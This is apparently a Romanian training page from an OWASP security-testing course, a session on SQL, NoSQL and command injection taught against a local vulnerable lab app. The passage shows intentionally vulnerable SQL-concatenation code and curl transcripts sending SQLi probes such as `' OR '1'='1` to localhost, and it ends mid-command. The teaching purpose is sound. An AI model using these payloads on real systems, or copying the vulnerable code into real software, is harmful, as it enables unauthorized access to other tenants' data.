# Sesiunea 5: Injecții Server-Side — SQLi, NoSQLi și Command Injection

<div style="display: flex; gap: 12px; flex-wrap: wrap; margin: 1.5rem 0 0.5rem 0;">
  <a href="/pdfs/sessions/security-testing-owasp/session-5.pdf" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M5 20h14v-2H5v2zm0-10h4V4h6v6h4l-7 7-7-7z"/></svg>Vizualizează suportul de curs (PDF)</a>
  <a href="https://github.com/gdatcu/qualiadept-security-testing-owasp" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M12 2A10 10 0 0 0 2 12c0 4.42 2.87 8.17 6.84 9.5.5.08.66-.23.66-.5v-1.69c-2.77.6-3.36-1.34-3.36-1.34-.46-1.16-1.11-1.47-1.11-1.47-.91-.62.07-.6.07-.6 1 .07 1.53 1.03 1.53 1.03.87 1.52 2.34 1.07 2.91.83.09-.65.35-1.09.63-1.34-2.22-.25-4.55-1.11-4.55-4.92 0-1.11.38-2 1.03-2.71-.1-.25-.45-1.29.1-2.64 0 0 .84-.27 2.75 1.02.79-.22 1.65-.33 2.5-.33.85 0 1.71.11 2.5.33 1.91-1.29 2.75-1.02 2.75-1.02.55 1.35.2 2.39.1 2.64.65.71 1.03 1.6 1.03 2.71 0 3.82-2.34 4.66-4.57 4.91.36.31.69.92.69 1.85V21c0 .27.16.59.67.5C19.14 20.16 22 16.42 22 12A10 10 0 0 0 12 2z"/></svg>Laborator FinPulse pe GitHub</a>
</div>

În Modulul 2 ai verificat **cine** are voie să facă o acțiune: autentificarea, sesiunile, JWT-urile (Sesiunea 3) și controlul accesului între tenanți și roluri (Sesiunea 4). Modulul 3 schimbă întrebarea: presupunem că utilizatorul este cine pretinde și are voie să folosească ruta, dar **ce face aplicația cu datele pe care le trimite?** Un filtru de căutare, un parametru de sortare, un câmp JSON sau numele unui fișier de export sunt, pentru aplicație, simple valori. Dacă ajung lipite într-o interogare SQL, într-un obiect de interogare MongoDB sau într-o linie de comandă, ele încetează să fie date și devin **instrucțiuni**. Aceasta este, în esență, injecția: una dintre cele mai vechi clase de vulnerabilități, încă prezentă în incidente majore, de la TalkTalk (2015) la MOVEit Transfer (2023).

Pentru un inginer QA, injecția are o calitate rară: se **testează sistematic**. Fiecare intrare are un context (șir de caractere, număr, nume de coloană, operator, argument de comandă), fiecare context are câteva sonde de detecție sigure, iar diferența dintre un răspuns normal și unul „ciudat” se poate măsura și automatiza. În această sesiune înveți metoda, o aplici pe trei rute reale ale laboratorului FinPulse și verifici remedierile până la nivel de linie de cod.

**La finalul acestei sesiuni vei putea:**

- să explici mecanismul comun al tuturor injecțiilor (date amestecate cu cod în același canal) și să identifici **sursele** și **destinațiile** (*sinks*) dintr-o aplicație;
- să recunoști **contextul** în care ajunge o valoare într-o interogare SQL (șir, număr, identificator în `ORDER BY`, cuvânt cheie, `LIMIT`/`OFFSET`) și să alegi sonda potrivită;
- să detectezi **SQL Injection** cu sonde non-distructive: eroarea la apostrof, apostroful dublat, contrastul boolean `AND '1'='1` / `AND '1'='2`, expresia `CASE WHEN` în `ORDER BY`, tipul greșit în `LIMIT`;
- să dovedești impactul fără să strici nimic: un rând de la alt tenant este dovadă, un `DROP TABLE` nu este niciodată necesar;
- să testezi **NoSQL operator injection** (`{"$ne": null}`, `$regex`, câmpuri neprevăzute) pe un API JSON;
- să testezi **OS command injection** (`;`, `&&`, `|`, `$( )`, detecția prin timp) pe un serviciu de export, pe shell-ul **simulat** al laboratorului;
- să verifici **remedierile reale**: interogări parametrizate, allowlist pentru coloane și direcții, validare de tip, fără shell (`execFile` cu argumente separate), și să explici de ce escaparea manuală, blocklist-urile și WAF-ul nu sunt remedieri;
- să scrii rapoartele de vulnerabilitate cu vectori CVSS 4.0 și testele Playwright de regresie, inclusiv un fuzzer table-driven pentru toți parametrii unei rute.

::: danger ⚖️ Doar pe medii autorizate
În această sesiune trimiți, pentru prima dată în curs, **payload-uri** construite intenționat ca să schimbe comportamentul unui interpretor. Regulile devin mai stricte, nu mai relaxate:

- Toate cererile merg **exclusiv** către laboratorul FinPulse local (`http://localhost:3000` vulnerabil, `http://localhost:3001` securizat) sau către OWASP Juice Shop rulat local în Docker.
- Folosești doar sonde de **detecție**: apostroful, contrastul boolean, `CASE WHEN`, comenzile false `id`/`whoami` din shell-ul simulat. Nu scrii niciodată `DROP`, `DELETE`, `UPDATE`, `INSERT`, `SHUTDOWN`, `xp_cmdshell`, `rm`, nu încerci *reverse shell*-uri și nu exfiltrezi date „ca să vezi cât de departe merge”.
- Instrumentele automate (sqlmap, scanerul activ ZAP) rulează **doar** pe laborator, cu nivelul de risc minim și numai după ce le-ai citit documentația. Pe un mediu de staging real ele pot modifica sau șterge date, chiar și cu setări „sigure”.
- Shell-ul din `POST /api/v1/exports` este **simulat** de laborator: nu pornește niciun proces, nu atinge sistemul de fișiere real și nu are acces la rețea. Comportamentul lui este realist ca să poți exersa, nu ca să poți ataca altceva.
:::

> 💡 Știai că? Injecția este **A03 în OWASP Top 10:2021** (care a absorbit și Cross-Site Scripting) și a coborât pe **A05 în ediția 2025**, nu pentru că ar fi dispărut, ci pentru că alte categorii (configurarea greșită, lanțul de aprovizionare) au crescut mai repede. Blocurile marcate cu promptul `qa@finpulse-lab:~$` provin din scripturile `examples/s5/` ale laboratorului. Fiecare ieșire afișată este **transcrierea reală** din GitHub Actions (workflow-ul `transcripts.yml`, rularea https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329303, lab v4); timpii de răspuns (`time=…`) diferă la fiecare rulare.

## Capitolul 1: Anatomia unei injecții 💉

::: info 🧠 Perspectivă
În cursul de Testare Manuală ai învățat partițiile de echivalență și valorile la limită: pentru un câmp „nume”, testezi gol, un caracter, 255 de caractere, diacritice. În securitate adaugi o partiție nouă, pe care testarea funcțională o ignoră aproape mereu: **caracterele care au sens pentru interpretorul din spatele câmpului**. Pentru SQL, apostroful. Pentru shell, punctul și virgula. Pentru MongoDB, un obiect în locul unui șir. Aceeași disciplină, alt oracol.
:::

### 1.1 Date și cod în același canal

Toate injecțiile au aceeași cauză: aplicația construiește un **text** care va fi interpretat de altcineva (motorul SQL, shell-ul, motorul de interogare MongoDB, un motor de template-uri) și **lipește** în el o valoare venită de la utilizator. Interpretorul nu are cum să știe ce parte a textului a scris programatorul și ce parte a venit din formular. Dacă valoarea conține caractere cu sens special, ea își schimbă rolul: din **dată** devine **cod**.

![Fig. 1 — Anatomia unei injecții: șablonul programatorului, valoarea utilizatorului, interpretorul](/images/sessions/security-testing-owasp/sec_s5/fig01_injection_anatomy.png)
<span class="image-caption">**Fig. 1** — Anatomia unei injecții: șablonul programatorului, valoarea utilizatorului, interpretorul:</span>

- Programatorul scrie un **șablon**: `... AND status='` + valoare + `'`. În mintea lui, valoarea va fi mereu `completed`, `pending` sau `failed`.
- Utilizatorul trimite `x' OR '1'='1`. Apostroful **închide** șirul deschis de programator, iar restul devine sintaxă SQL.
- Interpretorul primește un singur text și îl execută întreg: condiția `OR '1'='1'` este mereu adevărată, deci filtrul (inclusiv cel de tenant) nu mai contează.
- În partea de jos, varianta corectă: șablonul are un **loc rezervat** (`?`), iar valoarea călătorește **separat**. Interpretorul compilează întâi structura, apoi leagă valoarea ca dată, orice ar conține.
- **Concluzia:** injecția nu este o problemă de „caractere periculoase”, ci de **separare**. Remedierea reală separă structura de date; filtrarea caracterelor doar ascunde problema.

### 1.2 Surse și destinații (sources & sinks)

Ca să testezi sistematic, gândești în termeni de **surse** (de unde intră date controlate de utilizator) și **destinații** (*sinks*, locurile unde datele sunt interpretate). Harta din Sesiunea 1 îți dă sursele; codul și documentația îți dau destinațiile.

![Fig. 2 — Surse de date controlate de utilizator și destinațiile în care pot deveni cod](/images/sessions/security-testing-owasp/sec_s5/fig02_sources_sinks.png)
<span class="image-caption">**Fig. 2** — Surse de date controlate de utilizator și destinațiile în care pot deveni cod:</span>

- **Sursele directe:** parametrii din query string, corpul JSON sau al formularului, header-ele (`User-Agent`, `X-Forwarded-For`, `Referer`), cookie-urile, numele și conținutul fișierelor încărcate, segmentele de cale (`/reports/:id`).
- **Sursele indirecte:** date salvate anterior (un nume de client, un comentariu) și recitite mai târziu de un alt proces. Aici apare injecția de **ordinul doi** (*second-order*): valoarea este salvată corect, dar folosită nesigur la un export de noapte.
- **Destinațiile:** motorul SQL, motorul NoSQL, shell-ul sistemului de operare, LDAP, XPath, motoarele de template-uri (SSTI), header-ele HTTP (CRLF), fișierele de log, interpretorul unui model AI (prompt injection).
- O sursă poate ajunge în mai multe destinații: același câmp `filename` poate merge într-o comandă de conversie **și** într-o cale de fișier (path traversal, Sesiunea 6).
- **Concluzia:** pentru fiecare rând din Matricea Suprafeței de Atac (Sesiunea 1) adaugi o coloană nouă: „în ce destinație ajunge valoarea?”. Rândurile la care răspunsul este „SQL”, „shell” sau „query NoSQL” intră în planul de test al acestei sesiuni.

![Foto 1 — Seringi de diferite volume, cu ace hipodermice](/images/sessions/security-testing-owasp/photos/sec_s5_syringe.jpg)
<span class="image-caption">**Foto 1** — Seringi de diferite volume, cu ace hipodermice. Numele vulnerabilității vine din aceeași imagine: o substanță străină introdusă direct într-un sistem care o tratează ca pe una proprie. Sursa: Intropin, Wikimedia Commons, licență CC BY-SA 3.0 (https://commons.wikimedia.org/wiki/File:Syringe_with_needle_(2).JPG).</span>

### 1.3 Familia injecțiilor în clasificările pe care le folosești

| Clasificare | SQL Injection | NoSQL Injection | OS Command Injection |
|---|---|---|---|
| OWASP Top 10:2021 | A03 Injection | A03 Injection | A03 Injection |
| OWASP Top 10:2025 | **A05** Injection | **A05** Injection | **A05** Injection |
| OWASP API Security Top 10 | era **API8:2019 Injection**; ediția 2023 nu mai are o categorie separată (o regăsești la API10:2023 Unsafe Consumption of APIs, când datele vin de la un API terț) | idem | idem |
| CWE | CWE-89 | CWE-943 (Improper Neutralization of Special Elements in Data Query Logic) | CWE-78; CWE-88 pentru *argument injection* |
| OWASP WSTG | WSTG-INPV-05 (Testing for SQL Injection) | WSTG-INPV-05 (secțiunea NoSQL) | WSTG-INPV-12 (Testing for Command Injection) |
| OWASP ASVS 5.0 | V1 Encoding and Sanitization (interogări parametrizate), V2 Validation and Business Logic | V1, V2 | V1 (fără shell, argumente separate), V2 |

![Fig. 3 — Trasabilitatea unei injecții: de la categoria OWASP la testul din suită](/images/sessions/security-testing-owasp/sec_s5/fig03_traceability.png)
<span class="image-caption">**Fig. 3** — Trasabilitatea unei injecții: de la categoria OWASP la testul din suită:</span>

- În stânga, **categoria** (A03:2021 / A05:2025), pe care o recunoaște managementul și care apare în rapoarte de audit.
- La mijloc, **slăbiciunea** (CWE-89, CWE-943, CWE-78), pe care o recunosc dezvoltatorii și uneltele de analiză statică (SAST).
- Apoi **procedura de test** (WSTG-INPV-05, WSTG-INPV-12) și **cerința verificabilă** (ASVS V1/V2), pe care le folosești în planul de test.
- În dreapta, **artefactele tale**: raportul FP-SEC-501…503 și testele `injection.spec.ts` și `mission-injection-fuzz.spec.ts`.
- **Concluzia:** un finding bine clasificat poate fi urmărit în ambele direcții: de la o cerință de audit până la testul care o dovedește și invers.

> 💡 Știai că? OWASP Top 10:2021 a mutat **Cross-Site Scripting** în categoria Injection (A03), pentru că mecanismul este același: date interpretate ca cod, de data aceasta de browser. În curs tratăm XSS separat, în Sesiunea 6, pentru că testarea lui se face altfel (context HTML, DOM, CSP), dar în rapoarte îl clasifici tot ca A03:2021 / A05:2025, cu CWE-79.

### 1.4 De ce mai există injecția în 2026

Interogările parametrizate există de peste 25 de ani și orice framework modern le oferă implicit. Totuși, injecția apare în continuare în incidente mari. Cauzele pe care le vei recunoaște în proiectele reale:

- **Contextele care nu pot fi parametrizate:** numele de coloane și direcția sortării (`ORDER BY`), numele de tabele, lista de câmpuri. Programatorul descoperă că `?` nu funcționează acolo și revine la concatenare.
- **Interogările „raw” din ORM:** `sequelize.query()`, `knex.raw()`, `$queryRawUnsafe()` în Prisma, `.raw()`/`.extra()` în Django, HQL construit cu `+` în Hibernate. ORM-ul protejează doar API-ul lui standard.
- **Cod moștenit:** pagini vechi, preluate odată cu o achiziție, pe care nu le mai cunoaște nimeni (exact cazul TalkTalk, în Bonus).
- **Tipuri neașteptate:** un API JSON care primește un obiect acolo unde se aștepta la un șir (NoSQL injection), un parametru repetat care devine listă.
- **Shell-ul „comod”:** `exec("convert " + filename)` este mai scurt decât `execFile("convert", [filename])`.
- **Filtrele în locul separării:** un `replace("'", "")` care „rezolvă” bug-ul raportat și lasă deschise contextele numerice.

::: info 🧪 Exercițiu de reflexie
Alege o aplicație la care lucrezi (sau FinPulse) și listează cinci intrări care **nu** sunt câmpuri de formular vizibile: un parametru de sortare, un header, un nume de fișier, o valoare salvată și recitită, un câmp JSON imbricat. Pentru fiecare, scrie în ce destinație crezi că ajunge și cum ai putea afla sigur (documentația API, întrebarea către dezvoltator, mesajul unei erori, log-urile din staging). Păstrează lista: o vei transforma în plan de test în Capitolul 8.
:::

## Capitolul 2: SQL din perspectiva testerului 🗄️

::: info 🧠 Perspectivă
Nu trebuie să fii administrator de baze de date ca să testezi SQL Injection, dar trebuie să știi să citești o interogare și să-ți imaginezi cum arată ea pe server când trimiți un parametru. În cursul de Python ai scris interogări cu `sqlite3` și placeholder-e `?`; acum te uiți la aceeași interogare din partea cealaltă: ce se întâmplă dacă cineva **nu** a folosit placeholder-e.
:::

### 2.1 Interogarea din spatele listei de tranzacții

Ecranul „Tranzacții” din FinPulse are căutare, filtru de stare, sortare și paginare. Cererea arată așa:

```http
GET /api/v1/transactions?search=Stripe&status=completed&sort=amount&order=asc&page=1&limit=10 HTTP/1.1
Host: localhost:3000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9…
```

În modul vulnerabil, serverul construiește interogarea prin concatenare. Codul este exact cel din `lab/src/routes/api.js`:

```javascript
// VULNERABLE: every parameter is concatenated into the SQL text
let where = `WHERE tenantId='${tenant}' AND description LIKE '%${search}%'`;
if (status !== '') where += ` AND status='${status}'`;
const offset = (Number(page) - 1) * Number(limit);
const sql = `SELECT ${TX_COLUMNS} FROM transactions ${where} ORDER BY ${sort} ${order} LIMIT ${limit} OFFSET ${Number.isNaN(offset) ? page : offset}`;
```

Cu parametrii din cererea de mai sus, motorul SQLite primește textul:

```sql
SELECT id, tenantId, createdAt, description, counterparty, amount, currency, status
FROM transactions
WHERE tenantId='t-alpha' AND description LIKE '%Stripe%' AND status='completed'
ORDER BY amount asc LIMIT 10 OFFSET 0
```

Valoarea `t-alpha` vine din token-ul verificat, nu din cerere, dar este și ea lipită în text. Toate celelalte șase valori vin direct de la client.

### 2.2 Cinci contexte, cinci sonde diferite

![Fig. 4 — Contextele în care ajung parametrii într-o interogare SQL](/images/sessions/security-testing-owasp/sec_s5/fig04_sql_contexts.png)
<span class="image-caption">**Fig. 4** — Contextele în care ajung parametrii într-o interogare SQL:</span>

- **Literal șir de caractere** (`search`, `status`): valoarea stă între apostrofuri. Sonda clasică este apostroful: închide șirul și strică sintaxa.
- **Identificator** (`sort`): valoarea este numele unei coloane, fără apostrofuri. Apostroful nu mai este necesar: orice expresie SQL validă este acceptată (`CASE WHEN … END`, `(SELECT …)`). Placeholder-ele **nu** pot fi folosite aici.
- **Cuvânt cheie** (`order`): `asc`/`desc`. Orice text în plus continuă interogarea.
- **Număr** (`limit`, `page` → `OFFSET`): fără apostrofuri; sondele sunt tipul greșit (`abc`) și expresiile aritmetice (`5-1`).
- **Valoarea din token** (`tenantId`): nu este controlată direct de client, dar dacă token-ul ar putea fi falsificat (Sesiunea 3), ar deveni și ea o sursă.
- **Concluzia:** „am testat SQLi cu un apostrof în câmpul de căutare” nu înseamnă că ruta este sigură. Fiecare context are nevoie de propria sondă, iar contextele `ORDER BY` și `LIMIT` sunt cele mai des uitate, atât de testeri, cât și de dezvoltatori.

### 2.3 Tipurile de SQL Injection și ce folosim noi

![Fig. 5 — Tipurile de SQL Injection, de la cele vizibile la cele oarbe](/images/sessions/security-testing-owasp/sec_s5/fig05_sqli_taxonomy.png)
<span class="image-caption">**Fig. 5** — Tipurile de SQL Injection, de la cele vizibile la cele oarbe:</span>

- **In-band, error-based:** mesajul de eroare al bazei de date ajunge la client (`SQLITE_ERROR: unrecognized token…`). Cel mai ușor de detectat. FinPulse vulnerabil este exact așa.
- **In-band, UNION-based:** atacatorul adaugă `UNION SELECT` ca să lipească rezultatele altei interogări în răspuns. **Nu** îl folosim: este o tehnică de exfiltrare, nu de detecție.
- **Inferențial (blind), boolean:** răspunsul nu conține erori, dar se schimbă după cum o condiție injectată este adevărată sau falsă (`AND '1'='1` față de `AND '1'='2`). Este principala noastră tehnică de **confirmare**.
- **Inferențial (blind), time-based:** răspunsul este identic, dar o funcție de întârziere (`pg_sleep`, `WAITFOR DELAY`, `SLEEP`) dovedește execuția. Îl menționăm doar teoretic: pe medii partajate poate bloca conexiuni la baza de date.
- **Out-of-band:** baza de date este făcută să contacteze un server extern (DNS, HTTP). Exclus complet din curs.
- **Ordinul doi (second-order):** payload-ul este salvat curat și executat mai târziu, de alt cod. Se testează urmărind datele salvate până la toate locurile unde sunt refolosite.
- **Concluzia:** ca tester QA, ai nevoie doar de primele două tehnici sigure (eroarea și contrastul boolean) ca să dovedești vulnerabilitatea. Restul îl lași în seama unui pentest autorizat, cu reguli de angajament scrise.

### 2.4 Metoda de detecție în șapte pași

![Fig. 6 — Metoda QualiAdept de detecție a injecției, în șapte pași](/images/sessions/security-testing-owasp/sec_s5/fig06_detection_workflow.png)
<span class="image-caption">**Fig. 6** — Metoda QualiAdept de detecție a injecției, în șapte pași:</span>

- **(1) Inventar:** toate intrările rutei (inclusiv cele „invizibile”: `sort`, `order`, `page`, `limit`, header-ele).
- **(2) Baseline:** cererea legitimă, cu răspunsul salvat (status, număr de rezultate, ordine). Fără baseline nu poți compara nimic.
- **(3) Sonda de sintaxă:** un caracter cu sens special pentru contextul respectiv (`'`, `"`, `)`, `abc` pentru numere). Cauți `500`, mesaje de bază de date, răspunsuri diferite.
- **(4) Contrastul:** două variante care ar trebui să dea același rezultat dacă input-ul este tratat ca dată, dar rezultate diferite dacă este tratat ca cod (`''` față de `'`, `AND '1'='1` față de `AND '1'='2`, `CASE WHEN 1=1` față de `CASE WHEN 1=2`).
- **(5) Dovada minimă de impact:** un rezultat pe care o interogare corectă nu l-ar putea întoarce niciodată (un rând al altui tenant). Te **oprești** aici.
- **(6) Raport:** cererea exactă, răspunsul, impactul, vectorul CVSS, remedierea propusă.
- **(7) Retest + regresie:** aceeași secvență pe varianta reparată, apoi testul automat în suită.
- **Concluzia:** fiecare pas produce o dovadă salvată. Un raport care sare de la pasul 3 la „ar putea șterge baza de date” nu va fi luat în serios; unul care arată pasul 5 nu poate fi contestat.

::: tip 💡 Analogia QualiAdept
Gândește-te la un dicteu. Profesorul (aplicația) dictează o propoziție, iar elevul (interpretorul) scrie exact ce aude. Dacă profesorul citește cu voce tare și textul scris de un părinte pe un bilet („…și apoi elevul pleacă acasă mai devreme”), elevul nu are cum să știe că acea parte nu face parte din lecție. Interogarea parametrizată înseamnă că biletul părintelui este pus într-un plic sigilat, cu eticheta „doar text de transcris”, nu citit în continuarea lecției.
:::

### 2.5 Un apostrof nu este un atac, dar este o întrebare

Mulți testeri evită apostroful de teamă că „vor strica ceva”. Pe un mediu autorizat, un apostrof în câmpul de căutare este o întrebare perfect legitimă: *„tratezi această valoare ca text?”*. Numele reale conțin apostrofuri (`O'Brien`, `D'Angelo`, `L'Oréal`), deci aplicația **trebuie** să le accepte. Un `500` la `O'Brien` este, înainte de toate, un bug funcțional care afectează clienți reali.

::: warning 🕵️ Ochiul de Tester: Diferențele contează mai mult decât erorile
Nu te opri la întrebarea „primesc eroare?”. Notează pentru fiecare sondă: **codul de stare**, **numărul de rezultate**, **ordinea** lor, **timpul de răspuns** și **lungimea** corpului. O aplicație care ascunde corect erorile (răspunde `200` cu listă goală la orice problemă) poate fi la fel de vulnerabilă; o vezi doar comparând `AND '1'='1` (rezultate normale) cu `AND '1'='2` (zero rezultate). În Postman poți salva aceste valori în variabile și le poți compara cu un test simplu în tab-ul *Post-response*; în Playwright, le compari direct în aserțiuni (Capitolul 8).
:::

## Capitolul 3: Laborator — SQL Injection pe lista de tranzacții 🧪

::: info 🧠 Perspectivă
Aplici metoda din Capitolul 2 pe ruta `GET /api/v1/transactions`, cu contul `tenantA_user` (Alice, Org Alpha). Org Alpha are 20 de tranzacții în seed (id-urile 9001–9020), Org Beta are 10 (9021–9030). Orice id peste 9020 care apare în răspunsul Alicei este o scurgere de date între tenanți, exact tipul de impact pe care l-ai documentat în Sesiunea 4 pentru BOLA, de data aceasta obținut printr-un alt mecanism.
:::

### 3.1 Baseline: ce întoarce ruta când totul este legitim

Înainte de orice sondă, salvezi comportamentul normal: căutarea „Stripe” cu starea `completed`, sortată crescător după sumă, și o pagină a doua cu cinci rezultate.

::: info 🧪 Laborator FinPulse: baseline-ul rutei de tranzacții
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s \
  "http://localhost:3000/api/v1/transactions?search=Stripe&status=completed&sort=amount&order=asc" \
  -H "Authorization: Bearer $TOKEN" | jq \
  '{total, page, limit, items: [.items[] | {id, description, amount, status}]}'
{
  "total": 2,
  "page": 1,
  "limit": 10,
  "items": [
    {
      "id": 9001,
      "description": "Încasare Stripe Payments Europe",
      "amount": 10,
      "status": "completed"
    },
    {
      "id": 9011,
      "description": "Încasare Stripe Payments Europe",
      "amount": 4200.7,
      "status": "completed"
    }
  ]
}

qa@finpulse-lab:~$ curl -s \
  "http://localhost:3000/api/v1/transactions?sort=id&order=asc&page=2&limit=5" -H \
  "Authorization: Bearer $TOKEN" | jq -c \
  '{page, limit, total, ids: [.items[].id]}'
{"page":2,"limit":5,"total":20,"ids":[9006,9007,9008,9009,9010]}
```

- Răspunsul are forma `{"items":[…],"page":1,"limit":10,"total":N}`. Pentru „Stripe” + `completed` există două tranzacții (9001 cu 10 EUR și 9011 cu 4200,70 EUR), sortate crescător.
- Paginarea funcționează: pagina a doua cu `limit=5`, sortată după `id`, conține 9006–9010, iar `total` rămâne 20 (toate tranzacțiile Org Alpha).
- În modul securizat, răspunsurile sunt **identice**. Este primul lucru pe care îl verifici după o remediere: funcționalitatea legitimă trebuie să rămână neschimbată (secțiunea 4.6).
:::

### 3.2 Sonda de sintaxă: apostroful și apostroful dublat

Trimitem un singur apostrof, întâi în `search` (context `LIKE '%…%'`), apoi în `status` (context `='…'`), și de fiecare dată varianta cu **două** apostrofuri. Variabila `F` este un filtru `jq` care afișează, pe scurt, fie eroarea, fie numărul de rezultate, tenanții și id-urile: astfel fiecare răspuns încape în câteva rânduri.

::: info 🧪 Laborator FinPulse: apostroful în modul vulnerabil
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "search='" -H \
  "Authorization: Bearer $TOKEN"
HTTP 500

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "internal_error",
  "message": "SQLITE_ERROR: unrecognized token: \"'\"",
  "sql": "SELECT id, tenantId, createdAt, description, counterparty, amount, currency, s
tatus FROM transactions WHERE tenantId='t-alpha' AND description LIKE '%'%' ORDER BY cre
atedAt desc LIMIT 10 OFFSET 0"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "search=''" -H \
  "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 0,
  "tenants": "",
  "ids": ""
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "status=completed'" \
  -H "Authorization: Bearer $TOKEN"
HTTP 500

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "internal_error",
  "message": "SQLITE_ERROR: unrecognized token: \"'completed''\"",
  "sql": "SELECT id, tenantId, createdAt, description, counterparty, amount, currency, s
tatus FROM transactions WHERE tenantId='t-alpha' AND description LIKE '%%' AND status='c
ompleted'' ORDER BY createdAt desc LIMIT 10 OFFSET 0"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "status=completed''" -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 0,
  "tenants": "",
  "ids": ""
}
```

- **Un apostrof** produce `500` și mesajul brut al motorului: `SQLITE_ERROR: unrecognized token: "'"`. Răspunsul conține chiar și **interogarea completă** (câmpul `sql`), cu numele tabelei și ale tuturor coloanelor: o scurgere de informații separată (CWE-209), pe care ai învățat să o recunoști în Sesiunea 2.
- **Două apostrofuri** dau `200` și zero rezultate. În SQL, `''` în interiorul unui șir înseamnă „un apostrof literal”, deci sintaxa redevine corectă. Perechea `'` → eroare / `''` → OK este semnătura clasică: input-ul tău face parte din sintaxa SQL.
- La `status`, aceeași perechi: `completed'` → `500`, `completed''` → `200` cu zero rezultate (nicio tranzacție nu are starea `completed'`).

Aceleași cereri pe modul securizat:

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "search='" -H \
  "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 0,
  "tenants": "",
  "ids": ""
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "search=''" -H \
  "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 0,
  "tenants": "",
  "ids": ""
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "status=completed'" \
  -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid status"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "status=completed''" -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid status"
}
```

- În `search`, apostroful este tratat ca **dată**: interogarea parametrizată caută descrieri care conțin un apostrof și nu găsește niciuna (`200`, zero rezultate). Nicio eroare, niciun mesaj intern.
- În `status`, valoarea trebuie să fie una dintre `completed`, `pending`, `failed`. Orice altceva primește `400 Invalid status`, înainte să ajungă la baza de date.
:::

### 3.3 Contrastul boolean și dovada între tenanți

Eroarea arată că apostroful ajunge în SQL. Contrastul boolean arată că **logica** interogării poate fi controlată: adăugăm la `status` o condiție mereu adevărată, apoi una mereu falsă, și comparăm cu baseline-ul.

::: info 🧪 Laborator FinPulse: contrastul boolean, vulnerabil vs. securizat
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "status=completed" \
  -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 12,
  "tenants": "t-alpha",
  "ids": "9019 9017 9016 9014 9012 9011 9009 9007 9006 9004"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "status=completed' AND '1'='1" -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 12,
  "tenants": "t-alpha",
  "ids": "9019 9017 9016 9014 9012 9011 9009 9007 9006 9004"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "status=completed' AND '1'='2" -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 0,
  "tenants": "",
  "ids": ""
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "status=x' OR '1'='1" --data-urlencode "limit=100" -H \
  "Authorization: Bearer $TOKEN"
